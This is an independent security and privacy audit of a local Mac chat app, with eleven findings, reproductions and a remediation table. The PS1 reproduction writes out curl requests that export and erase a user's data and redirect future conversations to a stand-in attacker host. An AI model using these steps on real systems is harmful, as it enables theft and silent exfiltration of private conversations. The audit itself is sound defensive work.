# Final privacy and security audit (independent)

Date: 2026-12-05. Auditor: independent reviewer (did not write this code). Code audited: the main working tree
`/home/user/sandbox/ananta` (not the frozen copies `ananta-p2code` / `ananta-bench`).

## Scope

The owner's six requirements:

1. Conversations stay on the Mac by default; any cloud mode is optional and off by default; no paid API needed; $0
   ongoing cost.
2. Memory is private and under the user's control, and deletion really deletes.
3. iPhone access is secure and exposes nothing beyond what the user enabled.
4. The installer and uninstaller do nothing unsafe.
5. No conversation text in logs, and no analytics.
6. Usual web security.

Files read:

- `ananta/server/app.py`, `ananta/cli.py` (serve, cert/CA, service, setup, fetch-texts), `ananta/config.py`,
  `ananta/llm/client.py`, `ananta/userdata.py`, `ananta/keychain.py`
- `ananta/search/embed.py`, the network-relevant parts of `ananta/voice/stt.py`, `ananta/voice/tts.py` and
  `ananta/guide/faithfulness.py`, the vector caches in `guide/kb.py` and `search/knowledge_index.py`
- `web/index.html`, `web/sw.js`, `web/assets/{render,ui,library,voice,chat,store,settings}.js`
- `Install Ananta.command`, `Uninstall Ananta.command`, `scripts/validate_mac.sh`, `config/model_pins.json`,
  `pyproject.toml`
- `docs/IPHONE.md`

Known issues: I read `docs/phase2/ISSUES.md` and `docs/phase2/changes/security.md` first. Issues already in the
register (D10, D11, D13, D15, D16 and the rest) are not reported again. Where a finding below is a residual that
`changes/security.md §2/§4` names but `ISSUES.md` does not track, I say so.

## Method

- **Code reading.** Every HTTP route and the guard middleware; the consent and external-model path; data deletion
  and export; the TLS, pairing and CA code; the launchd plist generation; and both installer scripts.
- **Network-call search.**
  - Searched for `requests`, `httpx`, `urllib`, `socket`, `snapshot_download`, `hf_hub_download`, `fetch(`,
    `http://`, `https://` and `subprocess` across `ananta/` (outside the ingesters), `web/` and the scripts.
  - Searched for telemetry and analytics: `telemetry`, `analytics`, `sentry`, `posthog`, `mixpanel`.
  - Searched for secrets (API-key, token and private-key patterns) and stray key or database files.
- **Probes.** Small Python scripts against `create_app()`, each with a fresh temporary `ANANTA_HOME`:
  - Starlette `TestClient` with a LAN client address, to act as a paired phone and as an unpaired stranger.
  - One real uvicorn socket on `127.0.0.1:18765`, queried with `curl` as root and as an unprivileged account
    (`setpriv --reuid=65534`).
  - A byte scan of `user.db*` files for canary strings.
  - Scripts are in the session scratchpad (`audit/probe1–5.py`); none touched the repository or any real data folder.
- **Tests.** I ran `tests/test_security.py`: 42 passed.
- **Not done.** I ran no models or index builds, and no macOS or iPhone checks were possible.

## Summary

| Severity | Count | Findings |
|---|---|---|
| Critical | 0 | — |
| High | 1 | PS1 |
| Medium | 2 | PS2, PS3 |
| Low | 8 | PS4 – PS11 |

## Findings

### PS1 (High): any local account or process has the owner's full rights over 127.0.0.1, including export, erase and "consenting" to send conversations off the Mac

**Evidence**

- `app.py:225-227`: `_loopback()` treats every connection from 127.0.0.1 or ::1 as the owner.
- The guard (`app.py:460-475`) asks loopback requests for no credential.
- Endpoints whose only check is loopback:
  - export (`app.py:1261-1268`)
  - erase (`app.py:1271-1293`)
  - settings that decide where conversations go (`_external_rules`, `app.py:613-657`)
  - pairing links and QR codes (`app.py:542-600`)
- Consent to an external destination is not tied to a person being present. It needs only the disclosure digest,
  which anyone can read from `GET /api/external/disclosure` (`app.py:606`, checked at `app.py:640`).

**Reproduction** (probe3, real socket; probe5)

- `user.db` is 0600, and `setpriv --reuid=65534 cat user.db` gives "Permission denied".
- As that same unprivileged account, `curl http://127.0.0.1:18765/api/export` returns the whole export, including
  the canary message.
- `curl -X POST … /api/erase -d '{"confirm":"ERASE"}'` returns `{"ok":true,"scope":"everything"}`: every
  conversation is gone.
- A local client with no Origin header can do this (curl sends none):
  1. `GET /api/external/disclosure?provider=openai&host=http://203.0.113.9:8080`
  2. `PUT /api/settings {"llm_provider":"openai","llm_host":"http://203.0.113.9:8080","external_consent":true,"external_disclosure":<digest>}`
     returns 200, and `State.llm()` then builds a client for that host with `external_consented=True`.

  From then on, every future conversation of the owner is sent to the attacker's server, in clear text.

**Impact**

On a Mac shared by a family, which is a realistic setting for this app, any other macOS login account can do all
of this while the owner's server runs. With fast user switching it keeps running. The other account can:

- read every conversation, case file (including the model's risk rating) and memory item;
- erase them;
- pair a device of its own;
- silently redirect future conversations to its own server.

The 0600/0700 file work (D11) is bypassed entirely through the API. Any local malware or a compromised local tool
can do the same with no user interaction. Requirement 1 ("never sent by default") then holds only against remote
attackers. `changes/security.md §2` names this residual ("loopback is trusted… shared Macs need a per-user
secret"), but `ISSUES.md` does not track it, and the consent bypass is not stated there.

**Recommended fix**

1. Require a per-user secret on loopback too. For example:
   - `ananta serve` writes a random token to a 0600 file;
   - the `Ananta.app` launcher (`osacompile`) and the installer open `http://127.0.0.1:8765/?k=<token>`;
   - the server exchanges the token for an HttpOnly, SameSite=Strict cookie and requires it on every `/api`
     request, loopback included.

   Another option is a Unix-domain socket with peer-credential checks.
2. Until then, at least make the external-destination change need an interactive confirmation that a background
   process cannot make by itself (for example, retyping a code the page shows). Show a persistent banner in the
   chat view whenever an external destination is active.
3. Track this in `ISSUES.md`.

### PS2 (Medium): "iPhone access" listens on all interfaces of every network the Mac joins, not just the home Wi-Fi

**Evidence**

- `cli.py:908`: the app's HTTPS listener binds `0.0.0.0:8766`.
- `cli.py:916`: the plain-HTTP CA listener binds `0.0.0.0:8767`.
- `cli.py:894`: `lan_enabled` is a persistent setting, so both listeners open at every start, on whatever network
  the Mac is on. That includes a café, hotel or office Wi-Fi, a VPN interface, and the Tailscale interface even when
  the Tailscale opt-in (`cert --tailscale on`) is off. Every Tailscale peer, shared nodes included, can reach port
  8766/8767.
- The UI and docs promise something narrower:
  - `web/assets/settings.js:249`: "Opens a secure (https) address on your home network";
  - `docs/IPHONE.md:82`: "It is only on your home network, by design".
- The CA page and the certificate, served to anyone who connects, carry `socket.gethostname()` in the CA's common
  name and SAN (`cli.py:312`). On a Mac that is typically "Firstname's-MacBook-Pro".

**Reasoning**

Data is still protected by the device cookie: probe1 shows an unpaired client gets 401 even with a forged
`Host: 127.0.0.1`. But the unauthenticated attack surface is exposed to strangers on untrusted networks, and so is
an identifying name. That surface is the TLS stack, `/pair`, the 401/421 responses and the CA listener. This
contradicts the requirement that "the server is not exposed beyond what the user enabled": the user enabled
"on this Wi-Fi".

**Recommended fix**

- Bind the LAN listener to the specific LAN interface address (and the Tailscale address only when opted in), and
  accept only peers in that interface's subnet.
- Remember the network (SSID or gateway MAC) on which access was enabled, and do not open the listeners on other
  networks without asking.
- Serve the CA listener only while the Settings › Use on iPhone page is open, or for 15 minutes after enabling.
- Use a neutral CA common name.

### PS3 (Medium): the "no Ollama cloud models" guard sits only at one API entry point and checks only the model's name

**Evidence**

- `app.py:672-678` refuses `llm_model` values matching `(^|[-:])cloud($|[-:])` in `PUT /api/settings` only.
- `State.llm()` (`app.py:188-206`) and `LLM.__init__` (`client.py:73-90`) treat any Ollama on 127.0.0.1 as local,
  whatever the model. So these paths bypass the guard:
  - `ananta model use gpt-oss:120b-cloud` (`cli.py:434` writes it unchecked);
  - `ANANTA_LLM_MODEL=…-cloud` (`config.py:180-182`);
  - a value stored before the guard existed;
  - an Ollama alias without "cloud" in its name (`ollama cp gpt-oss:120b-cloud mymodel`). A paired phone can also
    set that alias, because `llm_model` is not loopback-only (probe1: `llm_model=evil-alias` → 200).

**Reproduction** (probe4)

After `UserData().set_settings({"llm_model": "gpt-oss:120b-cloud"})`, `create_app().state.ananta.llm()` returns an
`ollama` client for that model with `external_consented=False`, and no `ExternalNotAllowed` is raised. With
`ANANTA_LLM_MODEL=kimi-k2:1t-cloud`, `Settings.destination()` is `None` ("stays on this computer").

**Impact**

If the user's Ollama is signed in to ollama.com, conversations go to Ollama's cloud with no disclosure or consent,
and the UI says the local model is in use. It needs a signed-in Ollama, so it is not the default. This is the same
class as FINAL_REVIEW F23, which was fixed only at the HTTP layer.

**Recommended fix**

- At inference time (`State.llm` or `LLM.__init__`), ask Ollama about the model: `POST /api/show`. Cloud models
  report a remote host; this needs verifying against the Ollama version in use.
- Treat any remote-backed model as an external destination that needs consent; cache the answer per model digest.
- Apply the same check in `cmd_model use` and when `ANANTA_LLM_MODEL` is read.
- Make `llm_model` loopback-only, like the other settings that decide where text goes.

### PS4 (Low): a paired phone can still destroy or bulk-read data, despite the D10 claim

**Evidence and reproduction** (probe1, paired phone)

`/api/export` and `/api/erase` are refused (403), but the phone can still:

- `GET /api/memory/export` → 200: every memory item and conversation summary (`app.py:1038`).
- `DELETE /api/memory` → removes all memory and summaries in one request (`app.py:1046`).
- `DELETE /api/conversations/{cid}` → 200, and the row is gone (`app.py:750`). Combined with
  `GET /api/conversations`, a short loop deletes everything.
- `DELETE /api/history`, journal and note deletion.
- Change machine settings that are not loopback-only (all 200):
  - `llm_model` (any installed model, see PS3), `llm_num_ctx` (`10000000` accepted);
  - `embed_backend`, `stt_model` (an arbitrary repository id or local path);
  - `memory_enabled`.

**Impact**

`changes/security.md` says a lost phone can no longer "take every conversation away, or destroy them, in one
request". It is now a few requests, or a loop. Reading one conversation at a time is a stated residual; the bulk
memory export and the deletions are not.

**Fix**

- Decide the phone's scope explicitly. Either make bulk deletes and memory export loopback-only as well, or document
  that a paired phone has full delete rights.
- Make the machine settings (`MACHINE_SETTINGS` in `userdata.py`) loopback-only.
- Validate `llm_num_ctx` against the tiers.

### PS5 (Low): no throttling or record of pairing attempts, and device sessions last a year

**Evidence**

- `/pair` (`app.py:494-505`) and the cookie check in the guard have no rate limit, lockout or log: in probe1, 200
  bad tokens in a row all got 401, and the valid link still worked.
- `DEVICE_COOKIE_AGE` is one year (`app.py:59`), with no idle expiry and no "last used" shown.

**Reasoning**

The pairing token is 144 bits (`token_urlsafe(18)`), single-use, with a 15-minute life, and the device token is
256 bits, so online guessing is infeasible. The real gaps are elsewhere:

- The owner cannot see that someone tried to pair.
- A phone that is lost unnoticed stays authorised for a year.

The cookie lifetime is a residual in `changes/security.md §4`, but `ISSUES.md` does not track it.

**Fix**

- Count failed `/pair` and failed cookie attempts per IP, back off after a few, and show "N failed pairing attempts"
  in Settings › Use on iPhone.
- Shorten the cookie life to 30–90 days with sliding renewal, and show "last used" for each device.

### PS6 (Low): edits and "what I understood" corrections leave the old text on disk; memory survives deleting the source conversation

**Evidence**

The "secure delete" scrub (`_scrub`, a `wal_checkpoint(TRUNCATE)`) runs only on delete paths. These update paths
do not scrub:

- `save_journal` and `save_note` updates (`userdata.py:411-435`);
- `set_case_file`, `set_memory_state` and `rename_conversation` (`userdata.py:295-303`);
- so also `POST /api/conversations/{cid}/understanding` (`app.py:981`), where the person removes or corrects a fact.

**Reproduction** (probe2)

After rewriting a journal entry, a note, a case-file summary, a memory_state fact and a title, each original canary
string is still in `user.db-wal`. They disappear only at the next delete anywhere. The WAL is in the data folder, so
Time Machine can back it up in that state.

**Also**

Deleting a conversation removes its messages and summary, but not memory items the person approved from it
(`memory.source_conversation`). The confirmation dialog (`web/assets/chat.js:487-489`) says only "Its messages will
be removed". This is defensible, but should be stated.

**Fix**

- Call `_scrub()` after any update that replaces personal text, at minimum the understanding correction and the
  journal and note edits.
- In the delete dialog, offer "also forget N remembered items from this conversation".

### PS7 (Low): no upper bound on some query sizes and request bodies

**Evidence**

- `passages`: `min(limit, 300)` (`app.py:1139`) and search `min(k, 100)` (`app.py:1180`) accept negative values.
  SQLite treats `LIMIT -1` as "no limit", so `?limit=-1` returns a whole edition (the Mahābhārata has tens of
  thousands of passages), and `k=-1` turns the `fts_indic` LIKE scan unbounded (`k*4`).
- JSON bodies are parsed whole before the 100,000-character check (`app.py:786`).
- `/api/stt` reads up to 60 MB into memory (`app.py:1358-1361`).
- Private conversations live in an unbounded in-memory dict until restart (`app.py:709-714`).

**Impact**

Memory/CPU denial of service by the owner's own browser, a paired phone, or (see PS1) another local account. No
data exposure.

**Fix**

Clamp to `max(1, …)`. Reject `Content-Length` above roughly 1 MB on JSON routes. Cap and expire private sessions.

### PS8 (Low): supply-chain residuals after D13

**Evidence**

- Ollama model pulls are by tag only (`cli.py:96-125`): no digests in `config/model_pins.json`. Ollama checks blob
  digests against the manifest it receives, but the manifest itself is not pinned.
- The embedding, reranker and voice Hugging Face downloads are not forced to the pinned revision
  (`stt.py:193-210`; fastembed in `embed.py:57-72`), and `verify-models` only warns on a mismatch (installer line
  "Warning: some downloaded model files do not match"). The app still uses the mismatched model. This is stated in
  `changes/security.md §2/§4`, not in `ISSUES.md`.
- `fetch-texts` clones upstream HEAD of `OliverHellwig/sanskrit` and `gita/gita` (`dcs.py:276`,
  `gita_dataset.py:84`) and downloads GRETIL and Project Madurai pages unpinned. This is data, not code, but it
  feeds passages that are quoted and placed in prompts.
- Ananta's own release is unsigned (stated residual).

**Fix**

Pin Ollama model manifests by digest (`ollama pull name@sha256:…`, or check `/api/show` digests after the pull).
Pass `revision=` to every Hugging Face download and refuse mismatches. Pin git commits and record hashes for the
fetched texts.

### PS9 (Low): an external destination may be plain http to a remote host

**Evidence**

`_external_rules` accepts any `http(s)` `llm_host` (`app.py:623-631`), and consent can be given for
`http://<remote>`. The disclosure does say "on another computer or over the internet", but it does not say "without
encryption".

**Impact**

When a person consents to a self-hosted server elsewhere (or an attacker sets one, see PS1), the conversation
crosses the network in clear text.

**Fix**

Require `https` for non-loopback, non-private hosts. Allow `http` only for RFC 1918 or Tailscale addresses, and then
add a "not encrypted" line to the disclosure text so the digest changes.

### PS10 (Low, needs confirmation on a Mac): the Ollama app installed by the installer phones home for updates

**Evidence**

The installer downloads and opens `Ollama.app` v0.40.21 (`Install Ananta.command:121-146`). As far as I know, the
Ollama macOS app checks ollama.com for updates by default and downloads them in the background. This could not be
confirmed for this version here.

**Impact**

- The machine contacts a third party periodically (version, OS, architecture). This contradicts "no phone-home" in
  spirit, though it carries no conversation content.
- The pinned and verified Ollama is replaced by a newer, unpinned build. That build is still signed by Ollama, but no
  longer the version the hash checked.

**Fix**

Check on a Mac. If confirmed, document it in the privacy section and tell the person how to turn off automatic
updates in Ollama's settings. Or run the `ollama` CLI server under Ananta's own launchd job instead of the app.

### PS11 (Low): uninstall leftovers

**Evidence**

`Uninstall Ananta.command`:

- does not delete `~/Library/Logs/Ananta-install.log`, which the installer appends with `tee -a`
  (`Install Ananta.command:31-33`). The log holds machine details, paths and the doctor output, but no
  conversation text.
- keeps the Keychain API key when the person keeps the data folder (stated).
- leaves Ollama and the downloaded model (stated).

**Fix**

Delete the install log, at least when the person deletes their data.

## Checked and found sound

**Default is local.**

- `Settings` defaults (`config.py:142-174`): `llm_provider="ollama"` at `127.0.0.1:11434`, `external_consent=False`,
  `memory_enabled=False`, `lan_enabled=False`.
- `LLM.__init__` refuses any non-loopback or Anthropic destination without `external_consented`, and requests never
  follow redirects (`client.py:73-91`).
- Consent is re-checked at inference (`State.llm`), bound to provider, host and disclosure digest, and settable only
  from loopback (but see PS1).
- No paid API is needed. Anthropic is optional, and the disclosure states the cost.

**Network calls.**

- Outside the ingesters, the only network clients are:
  - the LLM client;
  - the Ollama embed backend (`127.0.0.1`);
  - `cli.py`/`hardware.py`, which talk to local Ollama and Ananta only;
  - model downloads: Hugging Face, the Kokoro GitHub release (SHA-256 checked) and the NLI model (revision pinned and
    hashed).
- The launchd service runs with `ANANTA_OFFLINE=1` and `HF_HUB_OFFLINE=1` (`cli.py:1010-1013`), so it downloads
  nothing at runtime.
- No telemetry or analytics code: no Sentry, PostHog or similar, and no update check.
- The web UI loads nothing remote. CSP is `default-src 'self'` and `connect-src 'self'`.

**XSS.**

- `renderText`/`inline` (`render.js:12-108`) escapes all five HTML metacharacters before applying markdown, and then
  inserts only fixed tags. The citation-chip `data-ref` comes from `\d{1,2}`, and annotation text is re-derived from
  already-escaped HTML.
- `highlight()` and the transcript review escape before inserting `<mark>`.
- Everything else goes through `h()` text nodes.
- Model output can create no links. Helpline links come from server-side static data.
- CSP `script-src 'self'` with a hash for the one inline script blocks injected scripts even if escaping failed.
- SSE frames are `json.dumps`, so a newline cannot inject an event.

**CSRF, DNS rebinding and clickjacking.**

- The Host check is tied to the listening port.
- The Origin and `Sec-Fetch-Site` check covers state-changing methods; the opaque `null` origin and other-port
  same-site origins are refused.
- `X-Frame-Options: DENY` and `frame-ancestors 'none'`.
- No CORS headers; CORP and COOP are same-origin.

**SQL injection.** All user-supplied values are bound parameters. The only f-string SQL uses internal table names
(`userdata.py:116,511,515,536`) or fixed filter fragments (`core.py:200-212`). FTS syntax errors are caught.

**Path traversal.**

- The static files come from `StaticFiles` plus a fixed `index.html`.
- Passage ids are database keys.
- Export filenames are fixed.
- The STT upload suffix comes from a fixed MIME map.
- The CA app serves one fixed file.

**Pairing and TLS.**

- The single-use 15-minute token is compared in constant time.
- The device cookie is HttpOnly, Secure over https, and SameSite=Strict, and is stored only as a SHA-256 hash.
- An unpaired client gets 401 even with a forged Host header.
- The pairing link is not logged.
- The CA and server keys are written 0600 with no window of looser permissions.
- The CA is name-constrained to this Mac.
- The main app listener binds `127.0.0.1` only.

**Erase and export.**

- "Erase everything" deletes every table (future ones too), keeps only the machine settings, runs VACUUM and a WAL
  truncate with `secure_delete=ON`, removes the Keychain item, unpairs devices and truncates the logs. The canary
  test passes.
- Export masks the API key and omits device tokens.
- Memory can be viewed, edited, disabled, deleted (singly or all) and exported, and is off by default.
- Proposals are never stored without approval.
- Private conversations are never written to `user.db`, and the UI says they are forgotten at restart.

**Caches.**

- No user content is cached on disk. The vector caches (`vectors/kb-situations*.npz`, the knowledge index, safety
  prototypes, the Gītā alignment) hold only library or knowledge-base text.
- The service worker never caches `/api` or `/pair`.
- `localStorage` holds only UI preferences.
- The temporary audio and TTS text files live in `TemporaryDirectory`, which is removed afterwards.

**Logs.**

- The access log is off (`log_level="warning"`).
- `parse_json_loose` does not echo model output.
- No `print` or `log` of message text on the server path. Only `traceback.print_exc()` on errors, which carries
  exception messages and no conversation text in the paths reviewed.
- `logs/` is 0700 and its files 0600, and they are truncated by "erase everything".

**Keychain.** The key goes to `security -i` on stdin, never in argv. Values are validated against a strict regex.
The uninstaller removes the Keychain item along with the data.

**Installer.**

- No `curl | sh` and no `sudo`.
- uv and Ollama come from fixed versions over `--proto '=https' --tlsv1.2`, with SHA-256 compared.
- Ollama also gets codesign, `spctl` and Team ID checks.
- `uv sync --locked` uses a hash-locked `uv.lock`.
- Everything installs into `~/Library/Application Support/Ananta` and `~/Applications` (no admin rights).
- The launchd plist is generated with `plistlib`, with `Umask 077` and `KeepAlive` only on failure.
- The uninstaller removes only folders that are recognisably Ananta's and asks before deleting data.
- `scripts/validate_mac.sh` contacts only `127.0.0.1`.

**Secrets in the repository.** None. The only key-like string is a test fixture (`tests/test_security.py:100`),
and there are no `.pem`, `.key`, `.env` or `user.db` files.

## Remediation

Done 2026-12-05 in the main tree (not in the frozen evaluation copy). One line per finding is in
`docs/phase2/ISSUES.md` (PS1–PS11).

| Finding | Status | Where |
|---|---|---|
| PS1 (High) | Fixed | `ananta/owner.py` (new: owner secret, launch links, session tokens); `ananta/server/app.py` (owner guard for loopback, `/open`, confirmation-bound consent, proxy headers off); `ananta/cli.py` (`ananta open`, serve); `ananta/hardware.py` (CLI bench sends the Bearer secret); `Install Ananta.command` (Ananta.app runs `ananta open`); `web/assets/api.js`, `app.js`, `settings.js`, `web/sw.js` |
| PS2 (Medium) | Fixed, except remembering the home network | `ananta/cli.py` (LAN interface selection, per-address binds, rebind on network change, CA window and peer check, neutral CA name); `ananta/server/app.py` (peer subnet check, status); `web/assets/settings.js` |
| PS3 (Medium) | Fixed | `ananta/llm/client.py` (cloud name and `/api/show` remote check in the client, fail closed); `ananta/server/app.py`; `ananta/cli.py` (`model use`, `model pull`, `doctor`); `ananta/hardware.py` |
| PS4 (Low) | Fixed (single conversation deletes stay allowed from a phone, documented) | `ananta/server/app.py`; `web/assets/memory.js`, `settings.js` |
| PS5 (Low) | Fixed | `ananta/server/app.py` (failure count, 429, 90-day sliding cookie); `ananta/userdata.py` (`last_used`, idle expiry); `web/assets/settings.js` |
| PS6 (Low) | Partly fixed (no "also forget N items" option; dialog wording instead) | `ananta/userdata.py` (`_scrub` after updates); `web/assets/chat.js` |
| PS7 (Low) | Fixed | `ananta/server/app.py` (body limit middleware, clamps, private conversation cap/expiry) |
| PS8 (Low) | Partly fixed (voice models pinned; Ollama digests, fastembed revision, fetch-texts commits, signed release open) | `ananta/voice/stt.py` |
| PS9 (Low) | Fixed | `ananta/config.py` (`http_allowed`, "Not encrypted." disclosure line); `ananta/server/app.py`; `ananta/llm/client.py` |
| PS10 (Low) | Not fixed (needs a Mac); documented | `docs/INSTALL.md` |
| PS11 (Low) | Fixed | `Uninstall Ananta.command` |

Also changed: `scripts/validate_mac.sh` (uses `/api/health`); docs `README.md`, `docs/INSTALL.md`, `docs/IPHONE.md`,
`docs/TROUBLESHOOTING.md`, `docs/BEGINNER_GUIDE.md`, `docs/phase2/changes/security.md`.

**Tests.** New `tests/test_security_ps.py` (34 tests, one group per finding PS1–PS9 and PS11, incl. installer and
uninstaller checks). Updated for the new rules: `tests/test_api.py`, `tests/test_security.py` (consent needs the
confirmation), `tests/test_hardware.py` (fake Ollama answers `/api/show`), `tests/ui_harness.py` and
`tests/ui_check.mjs` (browsers sign in through a launch link). Headless Chromium (Playwright) check against a server
with a temporary data folder and no Ollama: an unsigned browser sees "Open Ananta from its app" and gets 401; the
launch link sets an HttpOnly, SameSite=Strict cookie not readable from script; the library shows; the used link
does not sign in a second browser; no page or CSP errors.

**Results.** Whole suite with a temporary `ANANTA_HOME`: 686 passed, 105 skipped (skips are "library.db not built",
tokenizer and NLI model absent, as before), 0 failed. Playwright sign-in check: all 9 checks passed.
